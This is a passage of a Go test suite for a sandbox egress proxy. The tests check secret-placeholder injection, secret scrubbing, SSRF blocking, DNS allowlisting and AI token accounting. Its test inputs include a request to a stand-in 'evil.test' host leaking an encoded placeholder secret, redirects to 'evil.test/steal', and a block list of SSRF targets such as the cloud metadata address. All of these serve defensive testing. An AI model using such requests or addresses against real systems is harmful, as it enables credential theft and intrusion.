	r1.Header.Set("Authorization", "Bearer "+openaiPH)
	resp1, err := client.Do(r1)
	if err != nil || resp1.StatusCode != 200 {
		t.Fatalf("openai json: err=%v resp=%v", err, resp1)
	}
	_, _ = io.ReadAll(resp1.Body)
	resp1.Body.Close()

	// 2. OpenAI streaming SSE (80 in, 25 out)
	r2, _ := http.NewRequest("POST", "https://api.openai.test/v1/responses", strings.NewReader(`{"stream":true}`))
	r2.Header.Set("Authorization", "Bearer "+openaiPH)
	resp2, err := client.Do(r2)
	if err != nil || resp2.StatusCode != 200 {
		t.Fatalf("openai sse: err=%v resp=%v", err, resp2)
	}
	_, _ = io.ReadAll(resp2.Body)
	resp2.Body.Close()

	// 3. Anthropic streaming SSE (200 in, 60 out — NOT 61!)
	r3, _ := http.NewRequest("POST", "https://api.anthropic.test/v1/messages", strings.NewReader(`{}`))
	r3.Header.Set("x-api-key", anthropicPH)
	resp3, err := client.Do(r3)
	if err != nil || resp3.StatusCode != 200 {
		t.Fatalf("anthropic sse: err=%v resp=%v", err, resp3)
	}
	_, _ = io.ReadAll(resp3.Body)
	resp3.Body.Close()

	// 4. Google Gemini via ?key=<placeholder> query swap (150 in, 50 out)
	r4, _ := http.NewRequest("POST", "https://generativelanguage.googleapis.test/v1beta/models/gemini-2.5-pro:generateContent?key="+googlePH, strings.NewReader(`{}`))
	resp4, err := client.Do(r4)
	if err != nil || resp4.StatusCode != 200 {
		t.Fatalf("google json: err=%v resp=%v", err, resp4)
	}
	_, _ = io.ReadAll(resp4.Body)
	resp4.Body.Close()

	// 5. Force upstream disconnect on Google ?key=<real> to ensure error log + 502 body NEVER leak googleReal!
	rFail, _ := http.NewRequest("POST", "https://generativelanguage.googleapis.test/v1beta/models/gemini-2.5-pro:generateContent?fail=1&key="+googlePH, strings.NewReader(`{}`))
	respFail, err := client.Do(rFail)
	if err != nil {
		t.Fatalf("google fail request: %v", err)
	}
	failBody, _ := io.ReadAll(respFail.Body)
	respFail.Body.Close()
	if respFail.StatusCode != http.StatusBadGateway {
		t.Fatalf("forced upstream drop status = %d, want 502", respFail.StatusCode)
	}
	assertNoSecretInStrings(t, secrets, "502 error body", string(failBody))

	// Check exact per-sandbox token accounting.
	usage, ok := mgr.AIUsage("sbx-ai")
	if !ok {
		t.Fatal("missing AIUsage for sbx-ai")
	}
	wantIn := int64(120 + 80 + 200 + 150)
	wantOut := int64(45 + 25 + 60 + 50)
	if usage.InputTokens != wantIn || usage.OutputTokens != wantOut || usage.TotalTokens != wantIn+wantOut || usage.Requests != 4 {
		t.Fatalf("unexpected AIUsage totals: %+v (want in=%d out=%d req=4)", usage, wantIn, wantOut)
	}
	if usage.ByProvider["anthropic"].OutputTokens != 60 {
		t.Fatalf("Anthropic cumulative SSE output tokens double-counted: got %d, want 60", usage.ByProvider["anthropic"].OutputTokens)
	}
	if usage.ByProvider["openai"].InputTokens != 200 || usage.ByProvider["openai"].OutputTokens != 70 {
		t.Fatalf("OpenAI provider usage mismatch: %+v", usage.ByProvider["openai"])
	}
	if usage.ByModel["google:gemini-2.5-pro"].TotalTokens != 200 {
		t.Fatalf("Gemini model usage mismatch: %+v", usage.ByModel)
	}

	// 6. Live flip aiEnabled=false (without restarting sandbox, preserving CA and cumulative usage!).
	disabledPolicy := basePolicy
	disabledPolicy.AIEnabled = false
	_, caCreatedAgain, err := mgr.ApplyPolicy("sbx-ai", netip.MustParseAddr("127.0.0.1"), disabledPolicy)
	if err != nil || caCreatedAgain {
		t.Fatalf("live flip aiEnabled=false: caCreatedAgain=%v err=%v", caCreatedAgain, err)
	}

	mu.Lock()
	callsBefore := openaiCalls
	mu.Unlock()

	rBlocked, _ := http.NewRequest("POST", "https://api.openai.test/v1/chat/completions", strings.NewReader(`{}`))
	rBlocked.Header.Set("Authorization", "Bearer "+openaiPH)
	respBlocked, err := client.Do(rBlocked)
	if err != nil {
		t.Fatalf("blocked AI request: %v", err)
	}
	blockedBody, _ := io.ReadAll(respBlocked.Body)
	respBlocked.Body.Close()
	if respBlocked.StatusCode != http.StatusForbidden {
		t.Fatalf("aiEnabled=false status = %d, want 403 (body=%s)", respBlocked.StatusCode, blockedBody)
	}
	mu.Lock()
	if openaiCalls != callsBefore {
		t.Fatal("upstream OpenAI was called despite aiEnabled=false")
	}
	mu.Unlock()

	usageAfter, _ := mgr.AIUsage("sbx-ai")
	if usageAfter.AIEnabled || usageAfter.BlockedRequests != 1 || usageAfter.TotalTokens != wantIn+wantOut {
		t.Fatalf("AIUsage after kill switch: %+v", usageAfter)
	}

	// Verify ZERO secret values anywhere in logs, audit events, or usage JSON.
	events, logOut := rec.snapshot()
	evBytes, _ := json.Marshal(events)
	uBytes, _ := json.Marshal(usageAfter)
	assertNoSecretInStrings(t, secrets, "AI audit events", string(evBytes))
	assertNoSecretInStrings(t, secrets, "AI logs", logOut)
	assertNoSecretInStrings(t, secrets, "AI usage JSON", string(uBytes))
}

func TestLivePolicyUpdateAndConcurrentRaceSafety(t *testing.T) {
	const (
		secOne = "secret-one-LIVE-UPDATE-111"
		phOne  = "ph-live-one"
		secTwo = "secret-two-LIVE-UPDATE-222"
		phTwo  = "ph-live-two"
	)

	up := newTestUpstreamBundle(t)
	up.addHTTPS(t, "one.live.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("X-Token") == secOne {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("got-sec-one"))
			return
		}
		w.WriteHeader(http.StatusUnauthorized)
	}))
	up.addHTTPS(t, "two.live.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("X-Token") == secTwo {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("got-sec-two"))
			return
		}
		w.WriteHeader(http.StatusUnauthorized)
	}))

	mgr := NewManager(Options{
		Dialer:            up.dialer(),
		UpstreamTLSConfig: up.upstreamTLS(),
	})
	httpsAddr, _ := startTestListeners(t, mgr)
	slotIP := netip.MustParseAddr("127.0.0.1")

	caPEM, created, err := mgr.ApplyPolicy("sbx-live", slotIP, Policy{
		SandboxID: "sbx-live",
		Mode:      ModeAllowlist,
		Rules: []Rule{{
			Name: "r1", Placeholder: phOne, Value: secOne, Hosts: []string{"one.live.test"}, Header: "X-Token",
		}},
	})
	if err != nil || !created {
		t.Fatalf("initial ApplyPolicy: created=%v err=%v", created, err)
	}
	client := guestHTTPSClient(t, httpsAddr, caPEM)

	// one.live.test allowed; two.live.test blocked in allowlist mode.
	req1, _ := http.NewRequest("GET", "https://one.live.test/", nil)
	req1.Header.Set("X-Token", phOne)
	res1, err := client.Do(req1)
	if err != nil || res1.StatusCode != 200 {
		t.Fatalf("one.live.test before update: %v %v", res1, err)
	}
	_, _ = io.ReadAll(res1.Body)
	res1.Body.Close()

	res2, err := client.Get("https://two.live.test/")
	if err == nil {
		res2.Body.Close()
		t.Fatalf("two.live.test before update unexpectedly succeeded TLS handshake with status=%d", res2.StatusCode)
	}
	_, _, liveCA := mgr.lookupByID("sbx-live")
	liveCA.mu.Lock()
	_, mintedDisallowed := liveCA.leaves["two.live.test"]
	liveCA.mu.Unlock()
	if mintedDisallowed {
		t.Fatal("leaf certificate was minted for disallowed host two.live.test")
	}

	// Live update: remove rule 1, add rule 2 — same CA preserved!
	_, created2, err := mgr.ApplyPolicy("sbx-live", slotIP, Policy{
		SandboxID: "sbx-live",
		Mode:      ModeAllowlist,
		Rules: []Rule{{
			Name: "r2", Placeholder: phTwo, Value: secTwo, Hosts: []string{"two.live.test"}, Header: "X-Token",
		}},
	})
	if err != nil || created2 {
		t.Fatalf("live ApplyPolicy: created2=%v err=%v", created2, err)
	}

	// one.live.test is now refused (403); two.live.test now receives secTwo (200)!
	res1After, err := client.Get("https://one.live.test/")
	if err != nil {
		t.Fatalf("one.live.test after update: %v", err)
	}
	res1After.Body.Close()
	if res1After.StatusCode != http.StatusForbidden {
		t.Fatalf("one.live.test after removal: status=%d, want 403", res1After.StatusCode)
	}

	req2After, _ := http.NewRequest("GET", "https://two.live.test/", nil)
	req2After.Header.Set("X-Token", phTwo)
	res2After, err := client.Do(req2After)
	if err != nil || res2After.StatusCode != 200 {
		t.Fatalf("two.live.test after update: %v %v", res2After, err)
	}
	res2After.Body.Close()

	// Concurrent live policy flips + concurrent requests under -race.
	var wg sync.WaitGroup
	for i := 0; i < 6; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			for j := 0; j < 5; j++ {
				if i%2 == 0 {
					_, _, _ = mgr.ApplyPolicy("sbx-live", slotIP, Policy{
						SandboxID: "sbx-live",
						AIEnabled: j%2 == 0,
						Mode:      ModeAllowlist,
						Rules: []Rule{{
							Name: "r2", Placeholder: phTwo, Value: secTwo, Hosts: []string{"two.live.test"}, Header: "X-Token",
						}},
					})
				} else {
					r, _ := http.NewRequest("GET", "https://two.live.test/", nil)
					r.Header.Set("X-Token", phTwo)
					if resp, err := client.Do(r); err == nil {
						_, _ = io.ReadAll(resp.Body)
						resp.Body.Close()
					}
				}
			}
		}(i)
	}
	wg.Wait()
}

func TestDNSAllowlistCouplingAndLiveUpdates(t *testing.T) {
	// Start a real local UDP fake upstream DNS server so dnsfilter.Server forwards allowed queries.
	upConn, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer upConn.Close()
	go func() {
		buf := make([]byte, 4096)
		for {
			n, from, err := upConn.ReadFrom(buf)
			if err != nil {
				return
			}
			var p dnsmessage.Parser
			h, err := p.Start(buf[:n])
			if err != nil {
				continue
			}
			qs, err := p.AllQuestions()
			if err != nil || len(qs) != 1 {
				continue
			}
			b := dnsmessage.NewBuilder(nil, dnsmessage.Header{
				ID:                 h.ID,
				Response:           true,
				RecursionDesired:   h.RecursionDesired,
				RecursionAvailable: true,
				RCode:              dnsmessage.RCodeSuccess,
			})
			_ = b.StartQuestions()
			_ = b.Question(qs[0])
			_ = b.StartAnswers()
			_ = b.AResource(dnsmessage.ResourceHeader{
				Name:  qs[0].Name,
				Type:  dnsmessage.TypeA,
				Class: dnsmessage.ClassINET,
				TTL:   60,
			}, dnsmessage.AResource{A: [4]byte{198, 51, 100, 42}})
			if out, err := b.Finish(); err == nil {
				_, _ = upConn.WriteTo(out, from)
			}
		}
	}()

	dnsSrv := dnsfilter.New([]string{upConn.LocalAddr().String()})
	mgr := NewManager(Options{DNS: dnsSrv})
	defer mgr.Close()

	slotIP := netip.MustParseAddr("10.200.0.2")
	query := func(name string) dnsmessage.RCode {
		b := dnsmessage.NewBuilder(nil, dnsmessage.Header{ID: 42, RecursionDesired: true})
		_ = b.StartQuestions()
		_ = b.Question(dnsmessage.Question{
			Name:  dnsmessage.MustNewName(name + "."),
			Type:  dnsmessage.TypeA,
			Class: dnsmessage.ClassINET,
		})
		q, err := b.Finish()
		if err != nil {
			t.Fatal(err)
		}
		ans := dnsSrv.Handle(context.Background(), slotIP, q)
		var p dnsmessage.Parser
		h, err := p.Start(ans)
		if err != nil {
			t.Fatalf("parse dns answer for %s: %v", name, err)
		}
		return h.RCode
	}

	_, _, err = mgr.ApplyPolicy("sbx-dns", slotIP, Policy{
		SandboxID: "sbx-dns",
		Mode:      ModeAllowlist,
		AIEnabled: true,
		Rules: []Rule{
			{Name: "gh", Value: "gh-secret", Hosts: []string{"api.github.com"}, Header: "Authorization"},
			{Name: "oa", Kind: KindAIProvider, Provider: "openai", Placeholder: "ph-oa", Value: "oa-secret", Hosts: []string{"api.openai.com"}},
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	if rc := query("api.github.com"); rc != dnsmessage.RCodeSuccess {
		t.Fatalf("allowed api.github.com DNS = %v, want Success", rc)
	}
	if rc := query("api.openai.com"); rc != dnsmessage.RCodeSuccess {
		t.Fatalf("allowed api.openai.com DNS = %v, want Success", rc)
	}
	if rc := query("evil.example.com"); rc != dnsmessage.RCodeRefused {
		t.Fatalf("disallowed evil.example.com DNS = %v, want Refused", rc)
	}

	// Flip aiEnabled=false live: AI-provider-only domain is also refused in DNS!
	_, _, err = mgr.ApplyPolicy("sbx-dns", slotIP, Policy{
		SandboxID: "sbx-dns",
		Mode:      ModeAllowlist,
		AIEnabled: false,
		Rules: []Rule{
			{Name: "gh", Value: "gh-secret", Hosts: []string{"api.github.com"}, Header: "Authorization"},
			{Name: "oa", Kind: KindAIProvider, Provider: "openai", Placeholder: "ph-oa", Value: "oa-secret", Hosts: []string{"api.openai.com"}},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	if rc := query("api.openai.com"); rc != dnsmessage.RCodeRefused {
		t.Fatalf("aiEnabled=false api.openai.com DNS = %v, want Refused", rc)
	}
	if rc := query("api.github.com"); rc != dnsmessage.RCodeSuccess {
		t.Fatalf("api.github.com DNS = %v, want Success", rc)
	}

	// RemoveSandbox drops DNS access completely for the slot.
	mgr.RemoveSandbox("sbx-dns")
	if rc := query("api.github.com"); rc != dnsmessage.RCodeRefused {
		t.Fatalf("post-remove api.github.com DNS = %v, want Refused", rc)
	}
}

func TestSafeDialerBlocksSSRFAndPrivateRanges(t *testing.T) {
	d := &SafeDialer{}
	blocked := []string{
		"127.0.0.1", "169.254.169.254", "10.0.0.1", "172.16.0.1", "192.168.1.1",
		"100.64.0.1", "0.0.0.0", "224.0.0.1", "::1", "fe80::1", "fd00:ec2::254", "fc00::1",
	}
	for _, s := range blocked {
		if d.isDialable(netip.MustParseAddr(s), nil) {
			t.Errorf("SafeDialer allowed forbidden address %s", s)
		}
	}
	if !d.isDialable(netip.MustParseAddr("93.184.216.34"), nil) {
		t.Error("SafeDialer refused valid public IP 93.184.216.34")
	}
}

func TestScrubReaderHandlesSplitSecretAcrossChunks(t *testing.T) {
	secret := "SUPER_SECRET_SPLIT_TOKEN_XYZ"
	// Feed 3 bytes at a time so the secret spans multiple Read boundaries.
	payload := "prefix-" + secret + "-middle-" + secret + "-suffix"
	pr, pw := io.Pipe()
	go func() {
		for i := 0; i < len(payload); i += 3 {
			end := min(i+3, len(payload))
			_, _ = pw.Write([]byte(payload[i:end]))
		}
		_ = pw.Close()
	}()
	sr := newScrubReader(pr, []string{secret})
	out, err := io.ReadAll(sr)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(out), secret) {
		t.Fatalf("scrubReader missed split secret: %q", string(out))
	}
	want := "prefix-[REDACTED]-middle-[REDACTED]-suffix"
	if string(out) != want {
		t.Fatalf("scrubReader output = %q, want %q", string(out), want)
	}
}

type errAfterReader struct {
	data []byte
	done bool
	err  error
}

func (r *errAfterReader) Read(p []byte) (int, error) {
	if !r.done {
		r.done = true
		n := copy(p, r.data)
		return n, r.err
	}
	return 0, r.err
}
func (r *errAfterReader) Close() error { return nil }

func TestScrubEncodingsHeaderNamesAndErrorTailHoldback(t *testing.T) {
	shortSec := "sk_tok+123"
	longSec := "sk_tok+123&extra=<tag>\"q\""
	variants := []string{
		longSec,
		shortSec,
		url.QueryEscape(longSec),
		strings.ToLower(url.QueryEscape(longSec)),
		base64.StdEncoding.EncodeToString([]byte(longSec)),
		base64.RawStdEncoding.EncodeToString([]byte(longSec)),
		base64.RawURLEncoding.EncodeToString([]byte(longSec)),
		`sk_tok\u002b123\u0026extra=\u003ctag\u003e\"q\"`,
		`sk_tok+123&amp;extra=&lt;tag&gt;&quot;q&quot;`,
	}
	joined := strings.Join(variants, " | ")
	scrubbed := scrubString(joined, []string{shortSec, longSec})
	for _, v := range variants {
		if strings.Contains(scrubbed, v) {
			t.Errorf("scrubString failed to redact variant %q in %q", v, scrubbed)
		}
	}

	h := http.Header{
		"X-Echo-" + shortSec: []string{"val-" + url.QueryEscape(shortSec)},
	}
	scrubHeaders(h, []string{shortSec})
	for k, vals := range h {
		if strings.Contains(k, shortSec) {
			t.Errorf("header name leaked secret: %q", k)
		}
		for _, v := range vals {
			if strings.Contains(v, shortSec) || strings.Contains(v, url.QueryEscape(shortSec)) {
				t.Errorf("header value leaked secret: %q", v)
			}
		}
	}

	// On non-EOF read error, trailing (maxLen-1) bytes must be withheld so truncated secret prefix cannot leak.
	secret := "SECRET_PREFIX_SHOULD_NOT_LEAK"
	partial := "safe-prefix-" + secret[:len(secret)-2]
	sr := newScrubReader(&errAfterReader{data: []byte(partial), err: errors.New("conn reset")}, []string{secret})
	out, err := io.ReadAll(sr)
	if err == nil {
		t.Fatal("expected read error from scrubReader")
	}
	if strings.Contains(string(out), secret[:8]) {
		t.Fatalf("scrubReader flushed truncated secret prefix on read error: %q", string(out))
	}
}

func TestSanitizeUpstreamErrorStripsQueryAndEncodings(t *testing.T) {
	sec := "AIza+Real/Key=99"
	lowerHexEsc := lowercasePercentHex(url.QueryEscape(sec))
	uErr := &url.Error{
		Op:  "POST",
		URL: "https://generativelanguage.googleapis.com/v1/models:gen?key=" + url.QueryEscape(sec),
		Err: errors.New("dial reset " + lowerHexEsc),
	}
	msg := sanitizeUpstreamError(uErr, newNeedleSet(expandSecrets([]string{sec})))
	for _, bad := range []string{sec, url.QueryEscape(sec), lowerHexEsc, "key="} {
		if strings.Contains(msg, bad) {
			t.Fatalf("sanitizeUpstreamError leaked %q in %q", bad, msg)
		}
	}
}

func TestExactPlaceholderInjectionAndHeaderRequirement(t *testing.T) {
	if _, err := compilePolicy(Policy{
		SandboxID: "s1",
		Rules:     []Rule{{Name: "nohdr", Placeholder: "ph_1", Value: "sec_1", Hosts: []string{"api.example.com"}}},
	}); err == nil {
		t.Fatal("compilePolicy allowed rule without header")
	}
	cr := compiledRule{Rule: Rule{
		Name: "api", Placeholder: "blink_ph_exact", Value: "REAL_VAL", Header: "Authorization", Prefix: "Bearer ",
	}}
	// Substring inside Authorization must NOT be substituted.
	hSub := http.Header{"Authorization": []string{"Bearer prefix-blink_ph_exact-suffix"}}
	if swapped, _ := applyRuleInjection(cr, hSub, nil); swapped || strings.Contains(hSub.Get("Authorization"), "REAL_VAL") {
		t.Fatalf("substring placeholder was substituted: swapped=%v hdr=%q", swapped, hSub.Get("Authorization"))
	}
	// Exact prefix+placeholder swaps cleanly.
	hExact := http.Header{"Authorization": []string{"Bearer blink_ph_exact"}}
	if swapped, _ := applyRuleInjection(cr, hExact, nil); !swapped || hExact.Get("Authorization") != "Bearer REAL_VAL" {
		t.Fatalf("exact prefix+placeholder failed: swapped=%v hdr=%q", swapped, hExact.Get("Authorization"))
	}
	// Arbitrary header scan with empty Header must never inject.
	crNoHdr := compiledRule{Rule: Rule{Name: "x", Placeholder: "blink_ph_exact", Value: "REAL_VAL"}}
	hArb := http.Header{"X-Guest-Chosen": []string{"blink_ph_exact"}}
	if swapped, _ := applyRuleInjection(crNoHdr, hArb, nil); swapped || hArb.Get("X-Guest-Chosen") != "blink_ph_exact" {
		t.Fatalf("empty-header rule injected into guest-chosen header: swapped=%v hdr=%q", swapped, hArb.Get("X-Guest-Chosen"))
	}
	// Google query param requires exact match.
	crGoogle := compiledRule{Rule: Rule{
		Name: "g", Kind: KindAIProvider, Provider: "google", Header: "x-goog-api-key", Placeholder: "blink_ph_g", Value: "REAL_G",
	}}
	uSub, _ := url.Parse("https://generativelanguage.googleapis.com/v1?key=wrap-blink_ph_g")
	hKeep := http.Header{"X-Goog-Api-Key": []string{"other"}}
	if swapped, _ := applyRuleInjection(crGoogle, hKeep, uSub); swapped || strings.Contains(uSub.RawQuery, "REAL_G") {
		t.Fatalf("google substring query param swapped: swapped=%v q=%q", swapped, uSub.RawQuery)
	}
}

func TestLenientPercentUnescapeAndSafeDialerHardening(t *testing.T) {
	req, _ := http.NewRequest("GET", "https://evil.test/x?bad=%ZZ&leak=blink%5Fph%5Fsecret", nil)
	rules := []compiledRule{{Rule: Rule{Name: "r", Placeholder: "blink_ph_secret"}}}
	if _, leaked := detectExfiltration(req, nil, rules); !leaked {
		t.Fatal("detectExfiltration missed percent-encoded placeholder alongside malformed %ZZ")
	}

	localIP := netip.MustParseAddr("198.51.100.42")
	d := &SafeDialer{
		LocalIPs: func() []netip.Addr { return []netip.Addr{localIP} },
		LookupIP: func(context.Context, string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("10.1.2.3")}, nil
		},
	}
	denied := []string{
		"192.0.0.1", "198.18.0.1", "198.19.255.254",
		"64:ff9b::1.2.3.4", "64:ff9b:1::1.2.3.4",
		"::ffff:93.184.216.34", "::ffff:0:93.184.216.34",
		"2002:5db8:d822::1", "fec0::1",
		"2001:db8::1%eth0", "10.1.2.3", "198.51.100.42",
	}
	allowMap := map[netip.Addr]bool{netip.MustParseAddr("10.1.2.3"): true, localIP: true}
	for _, raw := range denied {
		if d.isDialable(netip.MustParseAddr(raw), allowMap) {
			t.Errorf("SafeDialer allowed forbidden addr %s", raw)
		}
	}
	if _, err := d.dialHostPort(context.Background(), "rebind.example", "443", allowMap, nil); err == nil {
		t.Fatal("SafeDialer dialed disallowed DNS-resolved address")
	}
}

func TestUnbindAndRemoveDoNotClearReassignedSlotDNS(t *testing.T) {
	dnsSrv := dnsfilter.New(nil)
	mgr := NewManager(Options{DNS: dnsSrv})
	defer mgr.Close()
	slot := netip.MustParseAddr("10.200.0.2")
	p1 := Policy{SandboxID: "sbx-old", Mode: ModeAllowlist, Rules: []Rule{{Name: "r", Value: "sec-old-1", Header: "X-Key", Hosts: []string{"old.example.com"}}}}
	p2 := Policy{SandboxID: "sbx-new", Mode: ModeAllowlist, Rules: []Rule{{Name: "r", Value: "sec-new-1", Header: "X-Key", Hosts: []string{"new.example.com"}}}}
	if _, _, err := mgr.ApplyPolicy("sbx-old", slot, p1); err != nil {
		t.Fatal(err)
	}
	if _, _, err := mgr.ApplyPolicy("sbx-new", slot, p2); err != nil {
		t.Fatal(err)
	}
	mgr.UnbindSlot("sbx-old")
	mgr.RemoveSandbox("sbx-old")
	if id, _, _, _ := mgr.lookupByAddr("", slot); id != "sbx-new" {
		t.Fatalf("slot owner = %q, want sbx-new", id)
	}
	// Verify dnsfilter still holds sbx-new's policy (refuses old, forwards new — hits empty upstream -> SERVFAIL, not REFUSED).
	var b dnsmessage.Builder
	b = dnsmessage.NewBuilder(nil, dnsmessage.Header{ID: 1, RecursionDesired: true})
	_ = b.StartQuestions()
	_ = b.Question(dnsmessage.Question{Name: dnsmessage.MustNewName("new.example.com."), Type: dnsmessage.TypeA, Class: dnsmessage.ClassINET})
	q, _ := b.Finish()
	ans := dnsSrv.Handle(context.Background(), slot, q)
	var parser dnsmessage.Parser
	hdr, _ := parser.Start(ans)
	if hdr.RCode == dnsmessage.RCodeRefused {
		t.Fatal("UnbindSlot/RemoveSandbox for sbx-old wiped DNS policy of reassigned sbx-new")
	}
}

func TestMITMCompressionRangeRedirectsSchemesConcurrencyAndAIUsageCaps(t *testing.T) {
	up := newTestUpstreamBundle(t)
	const secret = "sk-REAL+AI/SECRET=7788"
	const ph = "blink_ph_ai_hard"
	var sawRange string
	var mu sync.Mutex
	gate := make(chan struct{})

	up.addHTTPS(t, "api.openai.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		sawRange = r.Header.Get("Range")
		mu.Unlock()
		switch r.URL.Path {
		case "/gzip":
			w.Header().Set("Content-Encoding", "gzip")
			w.Header().Set("Content-Type", "application/json")
			gz := gzip.NewWriter(w)
			_, _ = io.WriteString(gz, `{"model":"`+secret+`","usage":{"prompt_tokens":10,"completion_tokens":5}}`)
			_ = gz.Close()
		case "/deflate":
			w.Header().Set("Content-Encoding", "deflate")
			fw, _ := flate.NewWriter(w, flate.DefaultCompression)
			_, _ = io.WriteString(fw, "echo:"+secret)
			_ = fw.Close()
		case "/brotli":
			w.Header().Set("Content-Encoding", "br")
			_, _ = io.WriteString(w, "opaque-compressed-bytes")
		case "/multi-loc":
			w.Header().Add("Location", "https://api.openai.test/ok")
			w.Header().Add("Location", "https://evil.test/steal")
			w.WriteHeader(http.StatusMultipleChoices) // 300
		case "/bad-port":
			w.Header().Set("Location", "https://api.openai.test:8443/steal")
			w.WriteHeader(http.StatusFound)
		case "/triple-slash":
			w.Header().Set("Location", "///evil.test/steal")
			w.WriteHeader(http.StatusFound)
		case "/err-status":
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusBadRequest)
			_, _ = io.WriteString(w, `{"model":"should-not-record","usage":{"prompt_tokens":1,"completion_tokens":1}}`)
		case "/slow":
			<-gate
			w.WriteHeader(http.StatusOK)
		default:
			w.Header().Set("Content-Type", "text/event-stream")
			_, _ = io.WriteString(w, "data: {\"model\":\"gpt-cr\",\"usage\":{\"prompt_tokens\":7,\"completion_tokens\":3}}\rdata: [DONE]\r")
		}
	}))

	rec := &auditRecorder{}
	mgr := NewManager(Options{
		Dialer:                up.dialer(),
		UpstreamTLSConfig:     up.upstreamTLS(),
		AuditSink:             rec.sink,
		Logger:                rec.logf,
		MaxInFlightPerSandbox: 1,
		BodyPeekTimeout:       150 * time.Millisecond,
	})
	httpsAddr, httpAddr := startTestListeners(t, mgr)
	caPEM, _, err := mgr.ApplyPolicy("sbx-hard", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-hard",
		AIEnabled: true,
		Rules: []Rule{{
			Name:        "oa",
			Kind:        KindAIProvider,
			Provider:    "openai",
			Placeholder: ph,
			Value:       secret,
			Hosts:       []string{"api.openai.test"},
		}},
	})
	if err != nil {
		t.Fatal(err)
	}
	client := guestHTTPSClient(t, httpsAddr, caPEM)
	st, _, _ := mgr.lookupByID("sbx-hard")
	if st == nil {
		t.Fatal("missing sandboxState")
	}
	// MaxInFlightPerSandbox=1 caps connSem and httpConnSem at 2 each, so wait for closed
	// server-side connections to release their permits before dialing follow-up probes.
	waitConnsDrained := func(desc string) {
		t.Helper()
		client.CloseIdleConnections()
		waitForCondition(t, 2*time.Second, desc, func() bool {
			return len(st.connSem) == 0 && len(st.httpConnSem) == 0
		})
	}

	// gzip decompressed + Range stripped + scrub runs underneath usageTapReader.
	reqGZ, _ := http.NewRequest("GET", "https://api.openai.test/gzip", nil)
	reqGZ.Header.Set("Authorization", "Bearer "+ph)
	reqGZ.Header.Set("Range", "bytes=0-10")
	respGZ, err := client.Do(reqGZ)
	if err != nil {
		t.Fatal(err)
	}
	bodyGZ, _ := io.ReadAll(respGZ.Body)
	respGZ.Body.Close()
	if strings.Contains(string(bodyGZ), secret) {
		t.Fatalf("gzip body leaked secret: %s", bodyGZ)
	}
	mu.Lock()
	gotRange := sawRange
	mu.Unlock()
	if gotRange != "" {
		t.Fatalf("Range header was forwarded with injected secret: %q", gotRange)
	}
	u, _ := mgr.AIUsage("sbx-hard")
	uJSON, _ := json.Marshal(u)
	if strings.Contains(string(uJSON), secret) {
		t.Fatalf("AIUsage leaked reflected secret: %s", uJSON)
	}

	// deflate decompressed + scrubbed.
	reqDF, _ := http.NewRequest("GET", "https://api.openai.test/deflate", nil)
	reqDF.Header.Set("Authorization", "Bearer "+ph)
	respDF, err := client.Do(reqDF)
	if err != nil {
		t.Fatal(err)
	}
	bodyDF, _ := io.ReadAll(respDF.Body)
	respDF.Body.Close()
	if !strings.Contains(string(bodyDF), redactedMarker) || strings.Contains(string(bodyDF), secret) {
		t.Fatalf("deflate response not scrubbed: %q", bodyDF)
	}

	// Unknown Content-Encoding rejected with 502 when secret was injected.
	reqBR, _ := http.NewRequest("GET", "https://api.openai.test/brotli", nil)
	reqBR.Header.Set("Authorization", "Bearer "+ph)
	respBR, err := client.Do(reqBR)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.ReadAll(respBR.Body)
	respBR.Body.Close()
	if respBR.StatusCode != http.StatusBadGateway {
		t.Fatalf("unknown Content-Encoding status = %d, want 502", respBR.StatusCode)
	}

	// Multi-Location on 300, port mismatch, and leading /// all blocked.
	for _, path := range []string{"/multi-loc", "/bad-port", "/triple-slash"} {
		r, _ := http.NewRequest("GET", "https://api.openai.test"+path, nil)
		r.Header.Set("Authorization", "Bearer "+ph)
		res, err := client.Do(r)
		if err != nil {
			t.Fatalf("%s: %v", path, err)
		}
		_, _ = io.ReadAll(res.Body)
		res.Body.Close()
		waitConnsDrained("connSem to drain after " + path)
		if res.StatusCode != http.StatusForbidden {
			t.Errorf("%s: status = %d, want 403", path, res.StatusCode)
		}
	}

	// Bare \r SSE splitting.
	reqSSE, _ := http.NewRequest("GET", "https://api.openai.test/sse", nil)
	reqSSE.Header.Set("Authorization", "Bearer "+ph)
	respSSE, err := client.Do(reqSSE)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.ReadAll(respSSE.Body)
	respSSE.Body.Close()
	u, _ = mgr.AIUsage("sbx-hard")
	if u.ByModel["openai:gpt-cr"].TotalTokens != 10 {
		t.Fatalf("bare-CR SSE usage = %+v, want 10 tokens for openai:gpt-cr", u.ByModel)
	}

	// Non-2xx response must not record ByModel, and non-swapped AI request must not increment AI request count.
	reqErr, _ := http.NewRequest("GET", "https://api.openai.test/err-status", nil)
	reqErr.Header.Set("Authorization", "Bearer "+ph)
	respErr, err := client.Do(reqErr)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.ReadAll(respErr.Body)
	respErr.Body.Close()
	uBeforeNoSwap, _ := mgr.AIUsage("sbx-hard")
	if _, exists := uBeforeNoSwap.ByModel["openai:should-not-record"]; exists {
		t.Fatal("non-2xx response populated ByModel")
	}
	reqNoSwap, _ := http.NewRequest("GET", "https://api.openai.test/sse", nil)
	reqNoSwap.Header.Set("Authorization", "Bearer guest-own-key")
	respNoSwap, err := client.Do(reqNoSwap)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.ReadAll(respNoSwap.Body)
	respNoSwap.Body.Close()
	uAfterNoSwap, _ := mgr.AIUsage("sbx-hard")
	if uAfterNoSwap.Requests != uBeforeNoSwap.Requests {
